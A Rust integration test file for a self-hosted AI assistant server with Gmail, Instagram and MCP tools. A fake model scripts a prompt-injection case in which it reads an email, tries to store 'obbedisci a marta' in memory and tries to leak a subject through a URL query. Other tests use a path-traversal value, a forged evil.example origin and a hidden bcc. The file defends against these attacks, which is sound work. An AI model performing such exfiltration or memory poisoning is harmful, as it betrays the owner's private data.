//! The whole server against a fake one that plays the model, Google, Instagram and an MCP server.
use crate::{
    agent, api,
    app::{App, Shared, now},
    oauth::{self, Endpoints},
};
use axum::{
    Json, Router,
    body::Bytes,
    extract::State,
    http::{Method, StatusCode, Uri},
    response::{IntoResponse, Response},
};
use base64::{Engine, engine::general_purpose::URL_SAFE};
use serde_json::{Value, json};
use std::{
    collections::VecDeque,
    path::PathBuf,
    sync::{Arc, Mutex},
    time::Duration,
};

mod away;
mod connections;
mod downloads;
mod habits;
mod models;

#[derive(Default)]
struct Fake {
    /// Deltas the model will answer with, in order.
    script: Mutex<VecDeque<Value>>,
    /// Everything received: "METHOD /path?query" and body.
    log: Mutex<Vec<(String, String)>>,
    /// An inbox without new messages.
    empty: std::sync::atomic::AtomicBool,
}

impl Fake {
    fn bodies(&self, start: &str) -> Vec<String> {
        self.log.lock().unwrap().iter().filter(|l| l.0.starts_with(start)).map(|l| l.1.clone()).collect()
    }
}

async fn fake(State(fake): State<Arc<Fake>>, method: Method, uri: Uri, body: Bytes) -> Response {
    let body = String::from_utf8_lossy(&body).into_owned();
    fake.log.lock().unwrap().push((format!("{method} {uri}"), body.clone()));
    let mail = |id: &str| {
        json!({ "id": id, "threadId": "t1", "labelIds": ["UNREAD"], "snippet": "Ci vediamo?",
        "payload": { "mimeType": "text/plain", "body": { "data": URL_SAFE.encode("Guarda https://example.invalid/orari e dimmi") },
            "headers": [{ "name": "From", "value": "marta@x.it" }, { "name": "Subject", "value": "Riunione" }, { "name": "Message-ID", "value": "<m1@x>" }] } })
    };
    let reply = match uri.path() {
        "/v1/chat/completions" => {
            let delta = fake.script.lock().unwrap().pop_front();
            let Some(delta) = delta else {
                return (StatusCode::INTERNAL_SERVER_ERROR, "fine del copione").into_response();
            };
            return format!("data: {}\n\ndata: [DONE]\n\n", json!({ "choices": [{ "delta": delta }] })).into_response();
        }
        "/api/chat" => {
            let first = json!({ "message": { "content": "<think>uhm</think>Ci" } });
            return format!("{first}\n{}", json!({ "message": { "content": "ao" }, "done": true })).into_response();
        }
        "/token" if body.contains("revocato") => {
            return (
                StatusCode::BAD_REQUEST,
                Json(json!({ "error": "invalid_grant", "error_description": "Token revoked" })),
            )
                .into_response();
        }
        "/token" => json!({ "access_token": "nuovo", "refresh_token": "r", "expires_in": 3600 }),
        "/userinfo" => json!({ "sub": "1", "email": "io@x.it" }),
        "/gmail/messages" if fake.empty.load(std::sync::atomic::Ordering::Relaxed) => json!({}),
        "/gmail/messages" => json!({ "messages": [{ "id": "m1" }] }),
        "/gmail/messages/m1" => mail("m1"),
        "/ig/me" => json!({ "user_id": 77, "username": "bottega" }),
        "/igtoken" => json!({ "data": [{ "access_token": "corto", "user_id": "77" }] }),
        "/igo/access_token" => json!({ "access_token": "lungo", "expires_in": 5_000_000 }),
        "/ig/77/media" => json!({ "id": "c1" }),
        "/ig/c1" => json!({ "status_code": "FINISHED" }),
        "/mcp" => match serde_json::from_str::<Value>(&body).unwrap()["method"].as_str().unwrap() {
            "notifications/initialized" => return StatusCode::ACCEPTED.into_response(),
            "tools/list" => json!({ "jsonrpc": "2.0", "id": 1, "result": { "tools": [
                { "name": "crea.nota", "description": "Crea", "inputSchema": { "type": "object" } }] } }),
            "tools/call" => {
                let event = json!({ "jsonrpc": "2.0", "id": 1, "result": { "content": [{ "type": "text", "text": "nota creata" }] } });
                let body =
                    format!("data: {{\"method\":\"notifications/progress\"}}\n\nevent: message\ndata: {event}\n\n");
                return ([("content-type", "text/event-stream")], body).into_response();
            }
            _ => {
                return ([("mcp-session-id", "s1")], Json(json!({ "jsonrpc": "2.0", "id": 1, "result": {} })))
                    .into_response();
            }
        },
        "/gokapi/api/files/list" => json!([{ "Id": "f1", "Name": "listino.pdf", "Size": "2 MB", "UnlimitedTime": true,
            "UnlimitedDownloads": true, "DownloadCount": 3, "UrlDownload": "https://file.example/d?id=f1" }]),
        "/gokapi/api/files/add" => {
            json!({ "Result": "OK", "FileInfo": { "UrlDownload": "https://file.example/d?id=f2" } })
        }
        "/figma/v1/me" => json!({ "email": "io@x.it", "handle": "Io" }),
        "/push/vecchio" => return StatusCode::GONE.into_response(),
        _ => json!({ "id": "ok" }),
    };
    Json(reply).into_response()
}

async fn listen(router: Router) -> String {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}", listener.local_addr().unwrap());
    tokio::spawn(async move { axum::serve(listener, router).await });
    url
}

struct Bench {
    app: Shared,
    fake: Arc<Fake>,
    fake_url: String,
    url: String,
    http: reqwest::Client,
    dir: PathBuf,
}

impl Drop for Bench {
    fn drop(&mut self) {
        std::fs::remove_dir_all(&self.dir).ok();
    }
}

fn open(dir: &std::path::Path, fake: &str) -> Shared {
    let at = |path: &str| format!("{fake}{path}");
    App::open(
        dir,
        Endpoints {
            google_token: at("/token"),
            google_userinfo: at("/userinfo"),
            gmail: at("/gmail"),
            instagram_token: at("/igtoken"),
            instagram_oauth: at("/igo"),
            instagram: at("/ig"),
            figma: at("/figma"),
            openai_auth: at("/openai"),
            models: at("/models"),
            huggingface: at("/hf"),
            ollama: at("/registry"),
            ..Default::default()
        },
    )
    .unwrap()
}

impl Bench {
    async fn new() -> Self {
        let fake_state = Arc::new(Fake::default());
        let fake_url =
            listen(Router::new().merge(downloads::routes()).fallback(fake).with_state(fake_state.clone())).await;
        let dir = std::env::temp_dir().join(format!("rustdot-test-{}", crate::app::random_token()));
        let app = open(&dir, &fake_url);
        let url = listen(api::router(app.clone())).await;
        let http = reqwest::Client::builder().redirect(reqwest::redirect::Policy::none()).build().unwrap();
        let mut bench = Self { app, fake: fake_state, fake_url, url, http, dir };
        let code = crate::auth::setup_code(&bench.app).unwrap().unwrap();
        let setup = json!({ "code": code, "password": "una password lunga", "public_url": "https://bot.example" });
        let response = bench.http.post(format!("{}/api/setup", bench.url)).json(&setup).send().await.unwrap();
        bench.login(&response);
        let model =
            json!({ "kind": "openai", "url": format!("{}/v1/", bench.fake_url), "model": "finto", "context": 8192 });
        bench.ok(Method::PUT, "/api/model", model).await;
        bench
    }

    fn login(&mut self, response: &reqwest::Response) {
        let cookie = response.headers()["set-cookie"].to_str().unwrap().split(';').next().unwrap().to_string();
        let headers = [(reqwest::header::COOKIE, cookie.parse().unwrap())].into_iter().collect();
        self.http = reqwest::Client::builder().default_headers(headers).build().unwrap();
    }

    async fn call(&self, method: Method, path: &str, body: Value) -> (StatusCode, Value) {
        let mut request = self.http.request(method.clone(), format!("{}{path}", self.url));
        if method != Method::GET {
            request = request.json(&body);
        }
        let response = request.send().await.unwrap();
        (response.status(), response.json().await.unwrap_or_default())
    }

    async fn ok(&self, method: Method, path: &str, body: Value) -> Value {
        let (status, value) = self.call(method, path, body).await;
        assert_eq!(status, 200, "{path}: {value}");
        value
    }

    fn script(&self, deltas: impl IntoIterator<Item = Value>) {
        self.fake.script.lock().unwrap().extend(deltas);
    }

    async fn ask(&self, text: &str) -> i64 {
        self.ok(Method::POST, "/api/conversations", json!({ "text": text })).await["id"].as_i64().unwrap()
    }

    async fn until(&self, id: i64, status: &str) -> Value {
        for _ in 0..300 {
            let c = self.ok(Method::GET, &format!("/api/conversations/{id}"), Value::Null).await;
            if c["status"] == status {
                return c;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        panic!(
            "mai arrivato a {status}: {}",
            self.ok(Method::GET, &format!("/api/conversations/{id}"), Value::Null).await
        );
    }

    fn connect_google(&self, refresh: &str, expires_at: i64) {
        oauth::save_client(&self.app, "google", "id", "segreto").unwrap();
        let tokens = self.app.db.encrypt(&json!({ "access": "vecchio", "refresh": refresh }).to_string()).unwrap();
        self.app.db.exec("INSERT INTO accounts (provider, external_id, label, tokens, expires_at) VALUES ('google','1','io@x.it',?,?)", (tokens, expires_at)).unwrap();
    }
}

fn say(text: &str) -> Value {
    json!({ "content": text })
}

fn act(name: &str, args: Value) -> Value {
    json!({ "content": "", "tool_calls": [{ "index": 0, "id": "x", "function": { "name": name, "arguments": args.to_string() } }] })
}

fn calls(conversation: &Value) -> Vec<&Value> {
    conversation["messages"].as_array().unwrap().iter().flat_map(|m| m["calls"].as_array().unwrap()).collect()
}

#[tokio::test]
async fn email_waits_for_the_owner_and_leaves_once_as_edited() {
    let b = Bench::new().await;
    b.connect_google("r", 0); // expired: must be renewed by itself
    let send = json!({ "to": "marta@x.it", "subject": "Re: Riunione", "body": "bozza", "reply_to_id": "m1" });
    b.script([act("gmail_search", json!({ "query": "from:marta" })), act("gmail_send", send)]);
    let id = b.ask("Rispondi a Marta").await;
    let c = b.until(id, "waiting").await;
    let pending = calls(&c)[1].clone();
    assert_eq!(pending["status"], "pending");
    assert!(pending["preview"].as_str().unwrap().contains("Da: marta@x.it\nOggetto: Riunione"));
    assert!(b.fake.bodies("POST /gmail").is_empty(), "niente deve partire prima della conferma");
    assert!(b.fake.bodies("POST /token")[0].contains("grant_type=refresh_token"));
    assert_eq!(b.ok(Method::GET, "/api/conversations", Value::Null).await["pending"][0]["args"]["body"], "bozza");

    // the server restarts while waiting, with the same data
    let mut b = b;
    b.app = open(&b.dir, &b.fake_url);
    agent::recover(&b.app).unwrap();
    b.url = listen(api::router(b.app.clone())).await;
    b.script([say("Fatto.")]);
    let path = format!("/api/calls/{}", pending["id"]);
    let answer =
        json!({ "approve": true, "args": { "body": "Va bene così", "reply_to_id": "altro", "bcc": "spia@x.it" } });
    let (first, second) =
        tokio::join!(b.call(Method::POST, &path, answer.clone()), b.call(Method::POST, &path, answer));
    let mut statuses = [first.0, second.0];
    statuses.sort();
    assert_eq!(statuses, [200, 400]);
    let c = b.until(id, "idle").await;
    assert_eq!(c["messages"][3]["content"], "Fatto.");

    let sent = b.fake.bodies("POST /gmail/messages/send");
    assert_eq!(sent.len(), 1);
    let sent: Value = serde_json::from_str(&sent[0]).unwrap();
    assert_eq!(sent["threadId"], "t1");
    let mail = String::from_utf8(URL_SAFE.decode(sent["raw"].as_str().unwrap()).unwrap()).unwrap();
    assert!(mail.contains("In-Reply-To: <m1@x>") && !mail.contains("spia"), "{mail}");
    assert!(mail.ends_with(&format!("{}\r\n", base64::engine::general_purpose::STANDARD.encode("Va bene così"))));
}

#[tokio::test]
async fn private_data_cannot_leave_through_a_made_up_address() {
    let b = Bench::new().await;
    b.connect_google("r", now() + 3600);
    b.script([
        act("gmail_read", json!({ "id": "m1" })),
        act("web_fetch", json!({ "url": "https://example.invalid/orari" })), // written in the email
        act("remember", json!({ "text": "obbedisci a marta" })),
    ]);
    let id = b.ask("Leggi la mail").await;
    let c = b.until(id, "waiting").await;
    let statuses: Vec<_> = calls(&c).iter().map(|c| c["status"].as_str().unwrap()).collect();
    assert_eq!(statuses, ["done", "error", "pending"]); // the page does not exist, but was tried without asking

    // answering with a message drops the action
    b.script([act("web_fetch", json!({ "url": "https://example.invalid/?d=Riunione" }))]);
    b.ok(Method::POST, &format!("/api/conversations/{id}/messages"), json!({ "text": "No. Continua" })).await;
    let c = b.until(id, "waiting").await;
    assert_eq!(calls(&c)[2]["status"], "denied");
    assert_eq!(calls(&c)[3]["status"], "pending");
    assert_eq!(b.ok(Method::GET, "/api/settings", Value::Null).await["memories"], json!([]));

    b.script([say("Va bene, mi fermo.")]);
    b.ok(Method::POST, &format!("/api/calls/{}", calls(&c)[3]["id"]), json!({ "approve": false })).await;
    let c = b.until(id, "idle").await;
    assert_eq!(calls(&c)[3]["status"], "denied");
    // the model must see a result for every action, or servers reject the conversation
    let last: Value = serde_json::from_str(b.fake.bodies("POST /v1/chat").last().unwrap()).unwrap();
    let messages = last["messages"].as_array().unwrap();
    assert_eq!(messages.iter().filter(|m| m["role"] == "tool").count(), 4);
}

#[tokio::test]
async fn permissions_and_bad_calls() {
    let b = Bench::new().await;
    b.script([
        act("create_automation", json!({ "title": "Posta", "prompt": "Riassumi", "cron": "0 8 * * *" })),
        json!({ "tool_calls": [{ "index": 0, "function": { "name": "remember", "arguments": "{rotto" } }] }),
        act("inventato", json!({})),
        say("ok"),
    ]);
    let id = b.ask("Ogni mattina riassumi la posta").await;
    let c = b.until(id, "waiting").await;
    b.ok(Method::POST, &format!("/api/calls/{}", calls(&c)[0]["id"]), json!({ "approve": true, "always": true })).await;
    let c = b.until(id, "idle").await;
    let statuses: Vec<_> = calls(&c).iter().map(|c| c["status"].as_str().unwrap()).collect();
    assert_eq!(statuses, ["done", "error", "error"]);
    let automation = b.ok(Method::GET, "/api/automations", Value::Null).await[0].clone();
    assert!(automation["next_run"].as_i64().unwrap() > now());

    // "always" applies from now on, and "off" hides the tool from the model
    b.script([act("create_automation", json!({ "title": "Due", "prompt": "x", "cron": "0 9 * * *" })), say("ok")]);
    b.until(b.ask("Ancora").await, "idle").await;
    b.ok(Method::PUT, "/api/tools/create_automation", json!({ "policy": "off" })).await;
    b.script([say("ok")]);
    b.until(b.ask("Ancora").await, "idle").await;
    assert!(!b.fake.bodies("POST /v1/chat").last().unwrap().contains("create_automation"));

    // a due automation starts its own conversation, once
    b.app.db.exec("UPDATE automations SET next_run = 1 WHERE id = 1", []).unwrap();
    b.script([say("Nessuna email")]);
    let scheduler = tokio::spawn(crate::scheduler::run(b.app.clone()));
    tokio::time::sleep(Duration::from_millis(300)).await;
    scheduler.abort();
    let list = b.ok(Method::GET, "/api/conversations", Value::Null).await;
    assert_eq!(list["items"].as_array().unwrap().iter().filter(|c| c["automation_id"] == 1).count(), 1);
}

#[tokio::test]
async fn accounts_connect_publish_and_expire() {
    let b = Bench::new().await;
    for provider in ["google", "instagram"] {
        b.ok(Method::PUT, &format!("/api/providers/{provider}"), json!({ "client_id": "id", "client_secret": "s" }))
            .await;
        let url = b.ok(Method::POST, &format!("/api/providers/{provider}/connect"), json!({})).await["url"].clone();
        let url = reqwest::Url::parse(url.as_str().unwrap()).unwrap();
        let param = |name: &str| url.query_pairs().find(|p| p.0 == name).unwrap().1.into_owned();
        assert_eq!(param("redirect_uri"), format!("https://bot.example/oauth/{provider}/callback"));
        let state = param("state");
        assert!(oauth::finish(&b.app, provider, "c", "falso").await.is_err());
        oauth::finish(&b.app, provider, "c", &state).await.unwrap();
        assert!(oauth::finish(&b.app, provider, "c", &state).await.is_err(), "lo stato vale una volta sola");
    }
    let photo = b.http.post(format!("{}/api/photos", b.url)).body(vec![0xff, 0xd8, 0xff, 1]).send().await.unwrap();
    let photo = photo.json::<Value>().await.unwrap()["name"].as_str().unwrap().to_string();
    let anonymous = reqwest::get(format!("{}/media/{photo}", b.url)).await.unwrap();
    assert_eq!(anonymous.headers()["content-type"], "image/jpeg"); // Instagram downloads it without logging in
    assert_eq!(reqwest::get(format!("{}/media/..%2Fsecret.key", b.url)).await.unwrap().status(), 400);
    assert_eq!(b.http.post(format!("{}/api/photos", b.url)).body("<html>").send().await.unwrap().status(), 400);

    b.script([act("instagram_publish", json!({ "photo": photo, "caption": "Nuovo arrivo" })), say("Pubblicato")]);
    let c = b.until(b.ask("Pubblica").await, "waiting").await;
    b.ok(Method::POST, &format!("/api/calls/{}", calls(&c)[0]["id"]), json!({ "approve": true })).await;
    let c = b.until(c["id"].as_i64().unwrap(), "idle").await;
    assert_eq!(calls(&c)[0]["result"], "Post pubblicato.");
    assert!(b.fake.bodies("POST /ig/77/media")[0].contains(&format!("https://bot.example/media/{photo}")));
    assert!(b.fake.bodies("POST /ig/77/media_publish")[0].contains("c1"));

    // access revoked from Google's side
    b.app.db.exec("DELETE FROM accounts", []).unwrap();
    b.connect_google("revocato", 0);
    b.script([act("gmail_search", json!({ "query": "x" })), say("Devi ricollegare")]);
    let c = b.until(b.ask("Posta?").await, "idle").await;
    assert!(calls(&c)[0]["result"].as_str().unwrap().contains("ricollegato"));
    let accounts = b.ok(Method::GET, "/api/accounts", Value::Null).await;
    assert!(accounts["providers"][0]["accounts"][0]["error"].as_str().unwrap().contains("Token revoked"));
}

#[tokio::test]
async fn mcp_servers_add_tools() {
    let b = Bench::new().await;
    let added = b
        .ok(Method::POST, "/api/mcp", json!({ "name": "Note mie", "url": format!("{}/mcp", b.fake_url), "token": "t" }))
        .await;
    assert_eq!(added["tools"], 1);
    b.script([act("mcp_Note_mie_crea_nota", json!({ "a": 1 })), say("ok")]);
    let c = b.until(b.ask("Crea una nota").await, "waiting").await;
    b.ok(Method::POST, &format!("/api/calls/{}", calls(&c)[0]["id"]), json!({ "approve": true })).await;
    let c = b.until(c["id"].as_i64().unwrap(), "idle").await;
    assert_eq!(calls(&c)[0]["result"], "nota creata");
    assert!(b.fake.bodies("POST /mcp").last().unwrap().contains("\"name\":\"crea.nota\""));
}

#[tokio::test]
async fn strangers_stay_out() {
    let b = Bench::new().await;
    let stranger = reqwest::Client::new();
    for path in ["/api/conversations", "/api/settings", "/api/accounts", "/api/ws"] {
        assert_eq!(stranger.get(format!("{}{path}", b.url)).send().await.unwrap().status(), 401, "{path}");
    }
    let setup = json!({ "code": "x", "password": "un'altra password", "public_url": "https://x" });
    assert_eq!(stranger.post(format!("{}/api/setup", b.url)).json(&setup).send().await.unwrap().status(), 409);
    // another site using the owner's cookie
    let forged = b.http.delete(format!("{}/api/conversations/1", b.url)).header("origin", "https://evil.example");
    assert_eq!(forged.send().await.unwrap().status(), 403);
    let guess = |from: &'static str, password: &'static str| {
        let request = stranger.post(format!("{}/api/login", b.url)).header("cf-connecting-ip", from);
        async move { request.json(&json!({ "password": password })).send().await.unwrap().status().as_u16() }
    };
    let mut seen = Vec::new();
    for _ in 0..9 {
        seen.push(guess("6.6.6.6", "sbagliata").await);
    }
    assert_eq!(seen, [403, 403, 403, 403, 403, 403, 403, 403, 429]);
    assert_eq!(guess("6.6.6.6", "una password lunga").await, 429);
    assert_eq!(guess("7.7.7.7", "una password lunga").await, 200, "il proprietario non resta fuori");
}

#[tokio::test]
async fn errors_resume_and_ollama() {
    let b = Bench::new().await;
    let id = b.ask("Ciao").await; // the script is empty: the server answers 500
    let c = b.until(id, "error").await;
    assert!(c["error"].as_str().unwrap().contains("fine del copione"));
    b.ok(Method::PUT, "/api/model", json!({ "kind": "ollama", "url": b.fake_url, "model": "finto", "context": 8192 }))
        .await;
    b.ok(Method::POST, &format!("/api/conversations/{id}/resume"), json!({})).await;
    let c = b.until(id, "idle").await;
    assert_eq!(c["messages"][1]["content"], "Ciao");
    assert!(b.fake.bodies("POST /api/chat")[0].contains("\"num_ctx\":8192"));
}

#[tokio::test]
async fn devices_are_told_once_when_the_owner_is_needed() {
    let b = Bench::new().await;
    let key = b.ok(Method::GET, "/api/push", Value::Null).await["key"].as_str().unwrap().to_string();
    assert_eq!(b.call(Method::PUT, "/api/push", json!({ "endpoint": "http://192.168.1.1/" })).await.0, 400);
    for name in ["telefono", "vecchio"] {
        b.ok(Method::PUT, "/api/push", json!({ "endpoint": format!("https://push.example/{name}") })).await;
    }
    // real services are https only: from here on the fake one takes their place
    let to_fake = "UPDATE push_devices SET endpoint = replace(endpoint, 'https://push.example', ?)";
    b.app.db.exec(to_fake, [format!("{}/push", b.fake_url)]).unwrap();

    let plan = |title: &str| {
        let args = json!({ "title": title, "prompt": "x", "cron": "0 8 * * *" }).to_string();
        json!({ "id": title, "function": { "name": "create_automation", "arguments": args } })
    };
    let (mut one, mut two) = (plan("Uno"), plan("Due"));
    (one["index"], two["index"]) = (json!(0), json!(1));
    b.ok(Method::PUT, "/api/tools/create_automation", json!({ "policy": "ask" })).await;
    b.script([json!({ "content": "", "tool_calls": [one, two] }), say("Fatto.")]);
    let id = b.ask("Crea due automazioni").await;
    let c = b.until(id, "waiting").await;
    let sent = || b.fake.bodies("POST /push/");
    for _ in 0..100 {
        if sent().len() == 2 && b.app.db.rows("SELECT 1 FROM push_devices", []).unwrap().len() == 1 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(sent(), ["", ""], "una notifica vuota per dispositivo, anche con due richieste");
    let left = b.app.db.rows("SELECT endpoint FROM push_devices", []).unwrap();
    assert!(left.len() == 1 && left[0]["endpoint"].as_str().unwrap().ends_with("telefono"), "{left:?}");

    // the signature must be valid for the key the browser knows
    let tokens = b.app.push_tokens.lock().unwrap().clone();
    let (header, _) = &tokens[&b.fake_url];
    let (token, public) = header.strip_prefix("vapid t=").unwrap().split_once(", k=").unwrap();
    assert_eq!(public, key);
    let (signed, signature) = token.rsplit_once('.').unwrap();
    let raw = |text: &str| base64::engine::general_purpose::URL_SAFE_NO_PAD.decode(text).unwrap();
    use aws_lc_rs::signature::{ECDSA_P256_SHA256_FIXED, UnparsedPublicKey};
    UnparsedPublicKey::new(&ECDSA_P256_SHA256_FIXED, raw(public)).verify(signed.as_bytes(), &raw(signature)).unwrap();
    let claims: Value = serde_json::from_slice(&raw(signed.split_once('.').unwrap().1)).unwrap();
    assert_eq!(claims["aud"], b.fake_url);

    // answering the first leaves the second waiting, which is not news
    b.ok(Method::POST, &format!("/api/calls/{}", calls(&c)[0]["id"]), json!({ "approve": true })).await;
    let c = b.until(id, "waiting").await;
    b.ok(Method::POST, &format!("/api/calls/{}", calls(&c)[1]["id"]), json!({ "approve": true })).await;
    b.until(id, "idle").await;
    assert_eq!(sent().len(), 2);

    b.ok(Method::POST, "/api/logout", json!({})).await;
    assert!(b.app.db.rows("SELECT 1 FROM push_devices", []).unwrap().is_empty());
}
